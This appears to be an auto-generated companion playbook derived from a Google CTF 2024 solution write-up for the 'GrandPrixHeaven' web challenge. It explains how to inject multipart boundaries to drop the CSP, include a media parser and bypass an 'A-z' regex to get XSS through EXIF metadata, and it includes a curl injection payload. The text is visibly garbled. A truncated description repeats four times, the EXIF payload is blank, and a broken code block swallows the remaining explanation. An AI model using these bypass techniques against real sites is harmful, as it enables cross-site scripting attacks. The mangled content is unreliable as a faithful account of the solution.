# Imported HTML

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A35E0C828EFFF749`
> Repository: google/google-ctf
> Original path: 2024/quals/web-grandprixheaven/solution/README.md
> Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2024/quals/web-grandprixheaven/solution/README.md
> License: Apache-2.0
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2024
**Difficulty:** 

## Description

1. Create jpb image with payload in EXIF metadata 2. Create a new car with payload that bypasses csp injection + parseInt() and isNum(), use static boundary to inject additional chunks 3. flag Challenge is 2 servers: heaven and template. Heaven is the main part of the challenge that players interact with. Template is a "template engine" of sorts, which generates HTML content out of bits of template pieces. The goal is to make the template server forget to render the CSP meta-tag, and include the mediaparser HTML chunk, which is normally not included anywhere. This media parser is used to extract EXIF metadata from uploaded .jpg files. It retrieves that content and sets it in the page using i

## Concept

1. Create jpb image with payload in EXIF metadata 2. Create a new car with payload that bypasses csp injection + parseInt() and isNum(), use static boundary to inject additional chunks 3. flag Challenge is 2 servers: heaven and template. Heaven is the main part of the challenge that players interact with. Template is a "template engine" of sorts, which generates HTML content out of bits of template pieces. The goal is to make the template server forget to render the CSP meta-tag, and include the mediaparser HTML chunk, which is normally not included anywhere. This media parser is used to extract EXIF metadata from uploaded .jpg files. It retrieves that content and sets it in the page using i

## Objective

Reproduce the documented solution for Imported HTML and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- TL;DR
- TL;DR (command 2)
- TL;DR (command 3)

## Tools

curl, exiftool

## Phases

### analysis: TL;DR

1. Create jpb image with payload in EXIF metadata 2. Create a new car with payload that bypasses csp injection + parseInt() and isNum(), use static boundary to inject additional chunks 3. flag Challenge is 2 servers: heaven and template. Heaven is the main part of the challenge that players interact with. Template is a "template engine" of sorts, which generates HTML content out of bits of template pieces. The goal is to make the template server forget to render the CSP meta-tag, and include the

```bash
exiftool -Exif:ImageDescription="

" test.jpg
```

### analysis: TL;DR (command 2)

1. Create jpb image with payload in EXIF metadata 2. Create a new car with payload that bypasses csp injection + parseInt() and isNum(), use static boundary to inject additional chunks 3. flag Challenge is 2 servers: heaven and template. Heaven is the main part of the challenge that players interact with. Template is a "template engine" of sorts, which generates HTML content out of bits of template pieces. The goal is to make the template server forget to render the CSP meta-tag, and include the

```js
try {
 needleBody = JSON.parse(grandPrix.custom);
 for (const [k, v] of Object.entries(needleBody)) {
 if (!TEMPLATE_PIECES.includes(v.toLowerCase()) || !isNum(parseInt(k)) || typeof(v) == 'object')
 throw new Error("invalid template piece");
 // don't be sneaky. We need a CSP!
 if (parseInt(k) == 0 && v != "csp") throw new Error("No CSP");
 }
 } catch (e) {
 console.log(`ERROR IN /fave/:GrandPrixHeaven:\n${e}`);
 return res.status(400).json({ error: "invalid custom body" });
 }
```

### analysis: TL;DR (command 3)

1. Create jpb image with payload in EXIF metadata 2. Create a new car with payload that bypasses csp injection + parseInt() and isNum(), use static boundary to inject additional chunks 3. flag Challenge is 2 servers: heaven and template. Heaven is the main part of the challenge that players interact with. Template is a "template engine" of sorts, which generates HTML content out of bits of template pieces. The goal is to make the template server forget to render the CSP meta-tag, and include the

```js
const parseMultipartData = (data, boundary) => {
 var chunks = data.split(boundary);
 // always start with the

element var processedTemplate = templates.head_start; // to prevent loading an html page of arbitrarily large size, limit to just 7 at a time let end = 7; if (chunks.length-1  item.replaceAll("\r\n", "")) .filter((item) => { return item != ''}) for (const item of Object.keys(templates)) { if (lines.includes(item)) { processedTemplate += templates[item]; } } } return processedTemplate; } ``` This functionality will trigger when you have a `custom` property to your car configuration, which is what is used to to send a POST request to the template server in the first place. Take note of both the IDs that come up, `img_id` and `config_id`. ``` PAYLOAD=$'{"0\\"--GP_HEAVENretrieve--GP_HEAVENmediaparser--GP_HEAVENhead_end--GP_HEAVENfaves--GP_HEAVENfooter\\r\\n\\r\\nthing": "csp"}' && \ curl -X POST -F "year=1337" -F "make=foo" -F "model=bar" -F "custom=$PAYLOAD" -F "image=@test.jpg" https://grandprixheaven-web.2024.ctfcompetition.com/api/new-car ``` All that's left is to bypass the regex check in `retrieve.js`. The mediaparser uses the `Requester` class defined in `retrieve.js` in order to retrieve media. However, the `Requester` class always prepends `https://grandprixheaven-web.2024.ctfcompetition.com/api/get-car/` to it (`this.url = new URL(url, 'https://grandprixheaven-web.2024.ctfcompetition.com/api/get-car/');`), so giving it your `img_id` will cause it to fail. The regex check, however, is actually broken: ```js let re = new RegExp(/^[A-z0-9\s_-]+$/i); if (re.test(path)) { // normalize let cleaned = path.replaceAll(/\s/g, ""); return cleaned; } else { throw new Error("regex fail"); } ``` `/^[A-z0-9\s_-]+$/i` - the issue is the fact that the regex uses `A-z` and not `A-Za-z`. This actually allows for characters in between the unicode character `Z` and the unicode character `a` ([more info](https://wtfjs.com/wtfs/2014-01-29-regular-expression-and-slash)): `[`, `\`, `]`, `^`, `_`, and "`". Further along, the URL constructor which creates the URL for mediaparser will normalize the URL - so things like backslashes become forwardslashes, for example. Use this to bypass the regex check and make the `Requester` class reach a `/media/` endpoint. Visit `https://grandprixheaven-web.2024.ctfcompetition.com/fave/$config_id?F1=\\media\\$img_id`. This should pop your XSS if you included the mediaparser and bypassed the `[A-z]` regex check.
```

## Source

- Repository: `google/google-ctf`
- Path: `2024/quals/web-grandprixheaven/solution/README.md`
- Commit: `3aae686bc6fc976304c7d50b9c3b6b6ada3613a7`
- URL: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2024/quals/web-grandprixheaven/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
